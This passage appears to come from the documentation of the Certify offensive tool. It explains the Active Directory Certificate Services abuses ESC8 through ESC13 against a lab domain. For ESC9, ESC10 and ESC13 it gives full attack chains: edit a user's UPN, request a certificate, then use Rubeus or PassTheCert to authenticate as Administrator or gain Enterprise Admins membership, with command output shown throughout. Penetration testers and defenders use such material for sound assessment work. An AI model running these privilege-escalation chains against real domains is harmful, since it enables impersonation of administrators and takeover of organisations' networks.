> Invoke-Command -ComputerName DC01 -ScriptBlock { whoami /all }

USER INFORMATION
----------------

User Name    SID
============ =============================================
corp\lowpriv S-1-5-21-976219687-1556195986-4104514715-1100


GROUP INFORMATION
-----------------

Group Name                Type   SID                                           Attributes
========================= ====== ============================================= ==================================================
...
CORP\TemporaryAdmins      Group  S-1-5-21-976219687-1556195986-4104514715-1102 Mandatory group, Enabled by default, Enabled group
CORP\Enterprise Admins    Group  S-1-5-21-976219687-1556195986-4104514715-519  Mandatory group, Enabled by default, Enabled group
...
```

# ESC8 - NTLM Relay to AD CS HTTP Endpoints
ESC8 is a misconfiguration in Active Directory Certificate Services (AD CS), which stems from insufficiently protected web enrollment services. Specifically, if a web enrollment service is not hosted over HTTPS with Channel Binding enforced, NTLM authentication attempts in the domain network can be relayed to the web enrollment service to request certificates for other domain principals.

According to [Certified Pre-Owned](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf), either of the following criteria comprise an ESC8 vulnerability:
- The `Certification Authority Web Enrollment` service is hosted over HTTP.
- The `Certification Authority Web Enrollment` service is hosted over HTTPS without Channel Binding.
- The `Certificate Enrollment Service` (CES) service is hosted over HTTPS without Channel Binding.
- The `Certificate Enrollment Policy` (CEP) service is hosted over HTTPS without Channel Binding.
- The `Network Device Enrollment Service` (NDES) server is hosted over HTTPS without Channel Binding.

While Certify does not facilitate abuse-functions for this vulnerability type, we can search for misconfigured `Certification Authority Web Enrollment` services using the `enum-cas --filter-vulnerable` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-cas --filter-vulnerable --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate authorities
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Root CAs

    ...

[*] NTAuthCertificates - Certificates that enable authentication:

    ...

[*] Enterprise/enrollment certificate authorities:

    Enterprise CA Name            : CORP-CA01-CA
    DNS Hostname                  : ca01.corp.local
    FullName                      : ca01.corp.local\CORP-CA01-CA
    Flags                         : SUPPORTS_NT_AUTHENTICATION, CA_SERVERTYPE_ADVANCED
    Cert SubjectName              : CN=CORP-CA01-CA, DC=corp, DC=local
    Cert Thumbprint               : CFBDC6826AC074EF86BE7774F959A2FF5F322DDC
    Cert Serial                   : 12D3E574A63DE7854A9E5A1F4CD56490
    Cert Start Date               : 21/05/2025 12.13.47
    Cert End Date                 : 21/05/2030 12.23.46
    Cert Chain                    : CN=CORP-CA01-CA,DC=corp,DC=local
    User Specifies SAN            : Disabled
    RPC Request Encryption        : Enabled
    RPC Admin Encryption          : Enabled
    Vulnerabilities
+     ESC8                        : The CA supports HTTPS web enrollment without channel binding.
    CA Permissions
      Owner: BUILTIN\Administrators             S-1-5-32-544

      Access Rights                                     Principal
      Allow  Enroll                                     NT AUTHORITY\Authenticated Users   S-1-5-11
    Enrollment Agent Restrictions : None

+   Legacy ASP Enrollment Website : https://ca01.corp.local/certsrv/

    Enrollment Web Service        : https://ca01.corp.local/CORP-CA01-CA_CES_Kerberos/service.svc

    Enabled Certificate Templates:
        ...

Certify completed in 00:00:00.4966358
```

Once a vulnerable web enrollment service has been identified, the most common abuse scenario involves using `Coercer` or `PetitPotam` to coerce a domain controller to authenticate to an attacker-controlled host and then relay the authentication attempt to the AD CS web enrollment service using `ntlmrelayx` in order to request a certificate from the `Domain Controller` certificate template. The resulting certificate can be used to perform a replication attack (dcsync) against the domain.

# ESC9 - Security Extension Disabled on Certificate Template
ESC9 is a misconfiguration in Active Directory Certificate Services (AD CS), which stems from insecure management of security features. Specificially, if the `Enrollment Flag` attribute for a certificate template includes the `NO_SECURITY_EXTENSION` flag, the certificate authority will not include a SID security extension in certificates issued from this template.

The misconfiguration was initially disclosed by [Oliver Lyak](https://x.com/ly4k_) in [this blogpost](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7), according to which the following criteria comprise an ESC9 vulnerability:
- The enterprise CA grants enrollment rights to the attacker-controlled user.
  - Otherwise, the user would be unable to request any certificates from the CA.
- The certificate template grants enrollment rights to the attacker-controlled user.
  - Otherwise, the user would be unable to request certificates based on the specific template.
- The "manager approval" feature is disabled for the certificate template.
  - Otherwise, a "CA Manager" would have to manually review and approve the certificate request.
- The "authorized signature" feature is disabled for the certificate template.
  - Otherwise, an enrollment agent would need to sign the certificate request on behalf of the requester.
- The certificate template defines an Extended Key Usage (EKU) that enables client authentication.
  - `Client Authentication` (`1.3.6.1.5.5.7.3.2`)
  - `PKINIT Client Authentication` (`1.3.6.1.5.2.3.4`)
  - `Smart Card Logon` (`1.3.6.1.4.1.311.20.2.2`)
  - `Any Purpose` (`2.5.29.37.0`)
  - `Subordinate CA` (No EKUs)
- The certificate template has been configured to not include the SID security extension.
  - Otherwise, the user can only request certificates that are strongly mapped to itself, and cannot impersonate others.

There are currently two documented methods for exploiting this misconfiguration.
- If [ESC6](#esc6---request-attribute-san-editf_attributesubjectaltname2) is enabled, we can supply an arbitrary Subject Alternative Name (SAN) for the vulnerable certificate. Since this uses the URL-based SAN format which contains the SID of the target user, this attack method will work even if *Strong Certificate Mapping* is **enabled**. For more information about this scenario, please refer to the attack described in [ESC6](#esc6---request-attribute-san-editf_attributesubjectaltname2).
- If *Strong Certificate Mapping* is **disabled** or in **compatibility mode** and we have `GenericWrite` rights on a principal that we can access and which has enrollment rights on the certificate template, we can abuse certificate mapping weaknesses to impersonate a target principal. For this attack to be possible, the certificate template must define a UPN-mappable or DNS-mappable flag in its `Certificate Name Flag` attribute.
  - `SUBJECT_ALT_REQUIRE_UPN`
  - `SUBJECT_ALT_REQUIRE_SPN` - This flag relies on the `userPrincipalName` attribute, despite the name hinting at SPN.
  - `SUBJECT_ALT_REQUIRE_DNS` - This does not work if the target is a user (as they do not have the `dNSHostName` attribute)

The second method consists of the following steps:
- Temporarily modify a mapping attribute of the principal to match that of the target principal that we want to impersonate.
  - If the template has the `SUBJECT_ALT_REQUIRE_UPN` flag or the `SUBJECT_ALT_REQUIRE_SPN` flag, the `userPrincipalName` attribute of the attacker-controlled principal must match the `userPrincipalName` or `sAMAccountName` attribute of the target principal.
  - If the template has the `SUBJECT_ALT_REQUIRE_DNS` flag, the `dNSHostName` attribute of the attacker-controlled principal must match the `dNSHostName` attribute of the target principal.
- Request a certificate from the vulnerable template. The issued certificate will contain a Subject Alternative Name (SAN) based on the mapping attribute of our requesting user (which is identical to that of our target principal).
- Revert the temporary mapping attribute modification. The target principal is now the only user in the domain with an attribute that matches the one in our issued certificate.
- Authenticate as the impersonated user. This is possible because there is no SID security extension in the certificate (due to ESC9) and the mapping attribute of the certificate matches only our target principal (after we reverted our own changes).

We can search for certificate templates with these conditions using the `enum-templates --filter-vulnerable` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-templates --filter-enabled --filter-vulnerable --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate templates
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Listing info about the enterprise certificate authority 'CORP-CA01-CA'

    ...

[*] Certificate templates found using the current filter parameters:

    Template Name                         : CustomNoExtension
    Enabled                               : True
    Publishing CAs                        : ca01.corp.local\CORP-CA01-CA
    Schema Version                        : 2
    Validity Period                       : 1 year
    Renewal Period                        : 6 weeks
+   Certificate Name Flag                 : SUBJECT_ALT_REQUIRE_UPN
+   Enrollment Flag                       : INCLUDE_SYMMETRIC_ALGORITHMS, PUBLISH_TO_DS, NO_SECURITY_EXTENSION
+   Manager Approval Required             : False
+   Authorized Signatures Required        : 0
+   Extended Key Usage                    : Client Authentication, Encrypting File System, Secure Email
    Certificate Application Policies      : Client Authentication, Encrypting File System, Secure Email
    Vulnerabilities
+     ESC9                                : The template has a client authentication EKU and no security extension.
    Permissions
      Enrollment Permissions
+       All Extended Rights         : NT AUTHORITY\Authenticated Users   S-1-5-11
      Object Control Permissions

Certify completed in 00:00:00.9512699
```

Once we have identified a vulnerable ESC9 certificate template that our attacker-controlled user has enrollment rights for, we can perform the weak certificate mapping attack. Since the certificate template contains the `SUBJECT_ALT_REQUIRE_UPN` flag, we must modify the `userPrincipalName` of our attacker-controlled user to match a target user that we want to impersonate (e.g. `Administrator`).

```pwsh
PS > Set-ADUser -Identity impersonator -UserPrincipalName 'Administrator'
PS > Get-ADUser -Identity impersonator

DistinguishedName : CN=impersonator,OU=Users,OU=Corp,DC=corp,DC=local
Enabled           : True
GivenName         : impersonator
Name              : impersonator
ObjectClass       : user
ObjectGUID        : 66e9a70c-6603-4199-967d-58be81907c02
SamAccountName    : impersonator
SID               : S-1-5-21-976219687-1556195986-4104514715-1101
Surname           :
UserPrincipalName : Administrator
```

We can then request a certificate based on the vulnerable template as the attacker-controlled user and obtain a certificate with a Subject Alternative Name (SAN) that contains the mapping attribute that will link to the target principal (e.g. `Administrator`). This can be done using the `request` command from Certify.

```
> Certify.exe request --ca ca01.corp.local\CORP-CA01-CA --template CustomNoExtension

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Request a certificate

[*] Current user context    : CORP\impersonator
[*] No subject name specified, using current context as subject.

[*] Template                : CustomNoExtension
[*] Subject                 : CN=impersonator, OU=Users, OU=Corp, DC=corp, DC=local

[*] Certificate Authority   : ca01.corp.local\CORP-CA01-CA
[*] CA Response             : The certificate has been issued.
[*] Request ID              : 1

[*] Certificate (PFX)       :

MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh...

Certify completed in 00:00:03.8732299
```

Once we have obtained the certificate, we can revert our mapping attribute modifications.

```pwsh
PS > Set-ADUser -Identity impersonator -Clear UserPrincipalName
PS > Get-ADUser -Identity impersonator

DistinguishedName : CN=impersonator,OU=Users,OU=Corp,DC=corp,DC=local
Enabled           : True
GivenName         : impersonator
Name              : impersonator
ObjectClass       : user
ObjectGUID        : 66e9a70c-6603-4199-967d-58be81907c02
SamAccountName    : impersonator
SID               : S-1-5-21-976219687-1556195986-4104514715-1101
Surname           :
UserPrincipalName : 
```

Now that only the target principal has a mapping attribute that matches the one in the issued certificate, we can authenticate as the target principal by presenting the issued certificate. This can be done using [Rubeus](https://github.com/GhostPack/Rubeus) with the `asktgt` command.

```
> Rubeus.exe asktgt /user:Administrator /certificate:MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh... /ptt

   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.0.2

[*] Action: Ask TGT

[*] Using PKINIT with etype rc4_hmac and subject: CN=lowpriv, OU=Users, OU=Corp, DC=corp, DC=local
[*] Building AS-REQ (w/ PKINIT preauth) for: 'corp.local\Administrator'
[*] Using domain controller: 10.10.10.10:88
[+] TGT request successful!
[*] base64(ticket.kirbi):

      doIGcjCCBm6gAwIBBaEDAgEWooIFfzCCBXthggV3MIIFc6ADAgEFoQ8bDU1FR0FLRUsuTE9DQUyiIjAg
      ...
[+] Ticket successfully imported!

  ServiceName              :  krbtgt/corp.local
  ServiceRealm             :  CORP.LOCAL
  UserName                 :  Administrator
  UserRealm                :  CORP.LOCAL
  StartTime                :  30/06/2025 18.13.10
  EndTime                  :  01/07/2025 04.13.10
  RenewTill                :  07/07/2025 18.13.10
  Flags                    :  name_canonicalize, pre_authent, initial, renewable, forwardable
  KeyType                  :  rc4_hmac
  Base64(key)              :  wAFNZlLQrfb4N92MQjR1fw==
  ASREP (key)              :  16C90B51B01389B03C92F422EFBFF805
```

Since the `/ptt` parameter was supplied to [Rubeus](https://github.com/GhostPack/Rubeus) when requesting the TGT, the ticket has been injected into the Kerberos ticket list, and we should be able to authenticate as the target user and access systems that the target user has access to.

```pwsh
> Invoke-Command -ComputerName DC01 -ScriptBlock { whoami }
CORP\Administrator
```

# ESC10 - Schannel Weak Certificate Mapping
ESC10 is a misconfiguration in Windows Secure Channel (Schannel), which stems from insecure management of new security features. Specificially, if the certificate mapping configuration of Schannel is reduced below the standard of *Strong Certificate Mapping*, an attacker can potentially abuse the weak certificate mapping to impersonate arbitrary users in the environment.

The misconfiguration was initially disclosed by [Oliver Lyak](https://x.com/ly4k_) in [this blogpost](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7), according to which the following criteria comprise an ESC10 vulnerability:
- The Schannel certificate mapping has been downgraded to allow `userPrincipalName` (UPN) mapping.
- We have `GenericWrite` rights on a user or computer object in the environment.

Additionally, we require a certificate template with the following criteria:
- The enterprise CA grants enrollment rights to the attacker-controlled user.
  - Otherwise, the user would be unable to request any certificates from the CA.
- The certificate template grants enrollment rights to the attacker-controlled user.
  - Otherwise, the user would be unable to request certificates based on the specific template.
- The "manager approval" feature is disabled for the certificate template.
  - Otherwise, a "CA Manager" would have to manually review and approve the certificate request.
- The "authorized signature" feature is disabled for the certificate template.
  - Otherwise, an enrollment agent would need to sign the certificate request on behalf of the requester.
- The certificate template defines an Extended Key Usage (EKU) that enables Schannel client authentication.
  - `Client Authentication` (`1.3.6.1.5.5.7.3.2`)
  - `Any Purpose` (`2.5.29.37.0`)
  - `Subordinate CA` (No EKUs)
- The certificate template must define a UPN-mappable or DNS-mappable flag in its `Certificate Name Flag` attribute.
  - `SUBJECT_ALT_REQUIRE_UPN`
  - `SUBJECT_ALT_REQUIRE_SPN` - This flag relies on the `userPrincipalName` attribute, despite the name hinting at SPN.
  - `SUBJECT_ALT_REQUIRE_DNS` - This does not work if the target is a user (as they do not have the `dNSHostName` attribute)

The attack scenario consists of the following steps:
- Temporarily modify a mapping attribute of the principal to match that of the target principal that we want to impersonate.
  - If the template has the `SUBJECT_ALT_REQUIRE_UPN` flag or the `SUBJECT_ALT_REQUIRE_SPN` flag, the `userPrincipalName` attribute of the attacker-controlled principal must match the `userPrincipalName` or `sAMAccountName` attribute of the target principal.
  - If the template has the `SUBJECT_ALT_REQUIRE_DNS` flag, the `dNSHostName` attribute of the attacker-controlled principal must match the `dNSHostName` attribute of the target principal.
- Request a certificate from the vulnerable template. The issued certificate will contain a Subject Alternative Name (SAN) based on the mapping attribute of our requesting user (which is identical to that of our target principal).
- Revert the temporary mapping attribute modification. The target principal is now the only user in the domain with an attribute that matches the one in our issued certificate.
- Authenticate over Schannel as the impersonated user. This is possible because Schannel ignores the SID security extension in the certificate and the mapping attribute of the certificate matches only our target principal (after we reverted our own changes).

We can search for certificate templates with these conditions using the `enum-templates --filter-client-auth` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-templates --filter-enabled --filter-client-auth --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate templates
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Listing info about the enterprise certificate authority 'CORP-CA01-CA'

    ...

[*] Certificate templates found using the current filter parameters:

    Template Name                         : User
    Enabled                               : True
    Publishing CAs                        : ca01.corp.local\CORP-CA01-CA
    Schema Version                        : 2
    Validity Period                       : 1 year
    Renewal Period                        : 6 weeks
+   Certificate Name Flag                 : SUBJECT_ALT_REQUIRE_UPN, SUBJECT_ALT_REQUIRE_EMAIL, SUBJECT_REQUIRE_EMAIL, SUBJECT_REQUIRE_DIRECTORY_PATH
    Enrollment Flag                       : INCLUDE_SYMMETRIC_ALGORITHMS, PUBLISH_TO_DS, AUTO_ENROLLMENT
+   Manager Approval Required             : False
+   Authorized Signatures Required        : 0
+   Extended Key Usage                    : Client Authentication, Encrypting File System, Secure Email
    Certificate Application Policies      : Client Authentication, Encrypting File System, Secure Email
    Permissions
      Enrollment Permissions
+       All Extended Rights         : CORP\Domain Users               S-1-5-21-976219687-1556195986-4104514715-513
      Object Control Permissions

Certify completed in 00:00:00.9512699
```

Once we have identified a certificate template that our attacker-controlled user can enroll in, we can perform the weak certificate mapping attack. Since the certificate template contains the `SUBJECT_ALT_REQUIRE_UPN` flag, we must modify the `userPrincipalName` of our attacker-controlled user to match a target principal that we want to impersonate. Please note that Schannel requires the full `userPrincipalName` format (e.g. `Administrator@corp.local`).

```pwsh
PS > Set-ADUser -Identity impersonator -UserPrincipalName 'Administrator@corp.local'
PS > Get-ADUser -Identity impersonator

DistinguishedName : CN=impersonator,OU=Users,OU=Corp,DC=corp,DC=local
Enabled           : True
GivenName         : impersonator
Name              : impersonator
ObjectClass       : user
ObjectGUID        : 66e9a70c-6603-4199-967d-58be81907c02
SamAccountName    : impersonator
SID               : S-1-5-21-976219687-1556195986-4104514715-1101
Surname           :
UserPrincipalName : Administrator@corp.local
```

We can then request a certificate based on the identified template as the attacker-controlled user and obtain a certificate with a Subject Alternative Name (SAN) that contains the mapping attribute that will link to the target principal (e.g. `Administrator`). This can be done using the `request` command from Certify.

```
> Certify.exe request --ca ca01.corp.local\CORP-CA01-CA --template User

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Request a certificate

[*] Current user context    : CORP\impersonator
[*] No subject name specified, using current context as subject.

[*] Template                : User
[*] Subject                 : CN=impersonator, OU=Users, OU=Corp, DC=corp, DC=local

[*] Certificate Authority   : ca01.corp.local\CORP-CA01-CA
[*] CA Response             : The certificate has been issued.
[*] Request ID              : 1

[*] Certificate (PFX)       :

MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh...

Certify completed in 00:00:03.8732299
```

Once we have obtained the certificate, we can revert our mapping attribute modifications.

```pwsh
PS > Set-ADUser -Identity impersonator -Clear UserPrincipalName
PS > Get-ADUser -Identity impersonator

DistinguishedName : CN=impersonator,OU=Users,OU=Corp,DC=corp,DC=local
Enabled           : True
GivenName         : impersonator
Name              : impersonator
ObjectClass       : user
ObjectGUID        : 66e9a70c-6603-4199-967d-58be81907c02
SamAccountName    : impersonator
SID               : S-1-5-21-976219687-1556195986-4104514715-1101
Surname           :
UserPrincipalName : 
```

Now that only the target principal has a mapping attribute that matches the one in the issued certificate, we can authenticate as the target principal by presenting the issued certificate. Since we rely on the weakened mapping settings for Schannel, we will authenticate to LDAPS using [PassTheCert](https://github.com/AlmondOffSec/PassTheCert/).

First, we write the issued certificate to a file (`cert.pfx`).

```pwsh
[IO.File]::WriteAllBytes("cert.pfx", [Convert]::FromBase64String("MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh..."))
```

Then, we can authenticate over LDAP Schannel with `PassTheCert` and confirm that we have successfully elevated our privileges by impersonating the `Administrator` user.

```
> PassTheCert.exe --server dc01.corp.local --cert-path cert.pfx --whoami
Querying LDAP As : u:CORP\Administrator
```

# ESC11 - NTLM Relay to AD CS RPC Interfaces
ESC11 is a misconfiguration in Active Directory Certificate Services (AD CS), which stems from insufficiently protected certificate authority RPC interfaces. Specifically, if the `ICertRequest` or the `ICertAdmin` certificate authority RPC services does not enforce encryption, NTLM authentication attempts in the domain network can be relayed to the RPC interfaces to perform certificate-related actions for other domain principals.

The misconfiguration was disclosed by [Sylvain Heiniger](https://x.com/sploutchy) in [this blogpost](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/), according to which the ESC11 vulnerability is present if the `IF_ENFORCEENCRYPTICERTREQUEST` interface flag is not set on the certificate authority. The `IF_ENFORCEENCRYPTICERTREQUEST` flag is, however, only responsible for enforcing encryption on the `ICertRequest` and the `ICertPassage` interfaces, and there is another flag, `IF_ENFORCEENCRYPTICERTADMIN`, that enforces encryption on the `ICertAdmin` interface. Since these are individual flags, it makes sense to monitor them both, as relaying NTLM authentications to either interface may result in an elevation of privileges.

While Certify does not facilitate abuse-functions for this vulnerability type, we can search for certificate authorities with unprotected RPC interfaces using the `enum-cas --filter-vulnerable` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-cas --filter-vulnerable --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate authorities
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Root CAs

    ...

[*] NTAuthCertificates - Certificates that enable authentication:

    ...

[*] Enterprise/enrollment certificate authorities:

    Enterprise CA Name            : CORP-CA01-CA
    DNS Hostname                  : ca01.corp.local
    FullName                      : ca01.corp.local\CORP-CA01-CA
    Flags                         : SUPPORTS_NT_AUTHENTICATION, CA_SERVERTYPE_ADVANCED
    Cert SubjectName              : CN=CORP-CA01-CA, DC=corp, DC=local
    Cert Thumbprint               : CFBDC6826AC074EF86BE7774F959A2FF5F322DDC
    Cert Serial                   : 12D3E574A63DE7854A9E5A1F4CD56490
    Cert Start Date               : 21/05/2025 12.13.47
    Cert End Date                 : 21/05/2030 12.23.46
    Cert Chain                    : CN=CORP-CA01-CA,DC=corp,DC=local
    User Specifies SAN            : Disabled
+   RPC Request Encryption        : Disabled
+   RPC Admin Encryption          : Enabled
    Vulnerabilities
+     ESC11                       : The CA does not enforce encryption on the ICertRequest interface.
    CA Permissions
      Owner: BUILTIN\Administrators             S-1-5-32-544

      Access Rights                                     Principal
      Allow  Enroll                                     NT AUTHORITY\Authenticated Users   S-1-5-11
    Enrollment Agent Restrictions : None

    Enabled Certificate Templates:
        ...

Certify completed in 00:00:00.5554340
```

# ESC12 - YubiHSM2
ESC12 is a vulnerability disclosed by Hans-Joachim Knobloch in [this blogpost](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm), which details a vulnerability in certificate authorities that stores their private key with the YubiHSM key storage provider. When this occurs, anyone with local unprivileged access to the CA server can extract the CA private key and forge arbitrary certificates to elevate their privileges.

While this is a cool attack, it is *very* niche, and as such is **not supported** by Certify.

# ESC13 - Authentication Mechanism Assurance (AMA)
ESC13 is a misconfiguration in Active Directory Certificate Services (AD CS), which stems from overly permissive enroll rights on special administrative certificate templates. Specifically, if a certificate template has been configured with an *Issuance Policy* that links to a domain group, then anyone who authenticates with a certificate issued from this template, will gain temporary membership into the linked domain group. This is defined as [Authentication Mechanism Assurance (AMA)](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/dd378897(v=ws.10)?redirectedfrom=MSDN) by Microsoft.

This configuration was first discovered by Adam Burford, and later tagged `ESC13` by [Jonas Bülow Knudsen](https://medium.com/@jonasblowknudsen) in [this blogpost](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53). According to the blogpost, the following criteria comprise an ESC13 vulnerability:
- The enterprise CA grants enrollment rights to the attacker-controlled user.
  - Otherwise, the user would be unable to request any certificates from the CA.
- The certificate template grants enrollment rights to the attacker-controlled user.
  - Otherwise, the user would be unable to request certificates based on the specific template.
- The "manager approval" feature is disabled for the certificate template.
  - Otherwise, a "CA Manager" would have to manually review and approve the certificate request.
- The "authorized signature" feature is disabled for the certificate template.
  - Otherwise, an enrollment agent would need to sign the certificate request on behalf of the requester.
- The certificate template defines an Extended Key Usage (EKU) that enables client authentication.
  - `Client Authentication` (`1.3.6.1.5.5.7.3.2`)
  - `PKINIT Client Authentication` (`1.3.6.1.5.2.3.4`)
  - `Smart Card Logon` (`1.3.6.1.4.1.311.20.2.2`)
  - `Any Purpose` (`2.5.29.37.0`)
  - `Subordinate CA` (No EKUs)
- The certificate template contains an issuance policy that links to an empty universal domain group.
  - Otherwise, we do not gain membership into the domain group when authenticating with the certificate.

We can search for certificate templates with these conditions using the `enum-templates --filter-vulnerable` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-templates --filter-enabled --filter-vulnerable --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate templates
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Listing info about the enterprise certificate authority 'CORP-CA01-CA'

    ...

[*] Certificate templates found using the current filter parameters:

    Template Name                         : TemporaryAdmin
    Enabled                               : True
    Publishing CAs                        : ca01.corp.local\CORP-CA01-CA
    Schema Version                        : 2
    Validity Period                       : 1 year
    Renewal Period                        : 6 weeks
    Certificate Name Flag                 : SUBJECT_ALT_REQUIRE_UPN
    Enrollment Flag                       : INCLUDE_SYMMETRIC_ALGORITHMS, PUBLISH_TO_DS
+   Manager Approval Required             : False
+   Authorized Signatures Required        : 0
+   Extended Key Usage                    : Client Authentication, Encrypting File System, Secure Email
    Certificate Application Policies      : Client Authentication, Encrypting File System, Secure Email
+   Certificate Issuance Policies         : Temporary Admin Issuance (linked to group 'CN=TemporaryAdmins,OU=Groups,OU=Corp,DC=corp,DC=local')
    Vulnerabilities
+     ESC13                               : The template has client authentication and an issuance policy linked to one or more domain group(s).
    Permissions
      Enrollment Permissions
+       Enrollment Rights           : CORP\Domain Users               S-1-5-21-976219687-1556195986-4104514715-513
      Object Control Permissions

Certify completed in 00:00:00.6795818
```

Once we have identified a vulnerable certificate template that our attacker-controlled user can enroll in, we can evaluate if the issuance policy links to a group that is worth compromising. This includes checking what the group is a member of, and what access control permissions the group has across the environment.

```pwsh
PS > Get-ADGroup TemporaryAdmins -Properties MemberOf,Members

DistinguishedName : CN=TemporaryAdmins,OU=Groups,OU=Corp,DC=corp,DC=local
GroupCategory     : Security
GroupScope        : Universal
MemberOf          : {CN=Enterprise Admins,CN=Users,DC=corp,DC=local}
Members           : {}
Name              : TemporaryAdmins
ObjectClass       : group
ObjectGUID        : 96a21f6c-8b35-4654-bc7d-4b9b7a40fbdd
SamAccountName    : TemporaryAdmins
SID               : S-1-5-21-976219687-1556195986-4104514715-1102
```

Since the `TemporaryAdmins` group is a member of the `Enterprise Admins` group, we deem that it is worth compromising, so we request a certificate from the template using the `request` command from Certify.

```
> Certify.exe request --ca ca01.corp.local\CORP-CA01-CA --template TemporaryAdmin

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Request a certificate

[*] Current user context    : CORP\lowpriv
[*] No subject name specified, using current context as subject.

[*] Template                : TemporaryAdmin
[*] Subject                 : CN=lowpriv, OU=Users, OU=Corp, DC=corp, DC=local

[*] Certificate Authority   : ca01.corp.local\CORP-CA01-CA
[*] CA Response             : The certificate has been issued.
[*] Request ID              : 1

[*] Certificate (PFX)       :

MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh...

Certify completed in 00:00:03.8732299
```

Once the certificate has been issued, we simply pass it to [Rubeus](https://github.com/GhostPack/Rubeus) with the `asktgt` command using our low-privileged user.

```
> Rubeus.exe asktgt /user:lowpriv /certificate:MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh... /ptt

   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.0.2

[*] Action: Ask TGT

[*] Using PKINIT with etype rc4_hmac and subject:
[*] Building AS-REQ (w/ PKINIT preauth) for: 'corp.local\lowpriv'
[*] Using domain controller: 10.10.10.10:88
[+] TGT request successful!
[*] base64(ticket.kirbi):

      doIGcjCCBm6gAwIBBaEDAgEWooIFfzCCBXthggV3MIIFc6ADAgEFoQ8bDU1FR0FLRUsuTE9DQUyiIjAg
      ...
[+] Ticket successfully imported!

  ServiceName              :  krbtgt/corp.local
  ServiceRealm             :  CORP.LOCAL
  UserName                 :  lowpriv
  UserRealm                :  CORP.LOCAL
  StartTime                :  02/07/2025 11.07.37
  EndTime                  :  02/07/2025 21.07.37
  RenewTill                :  09/07/2025 11.07.37
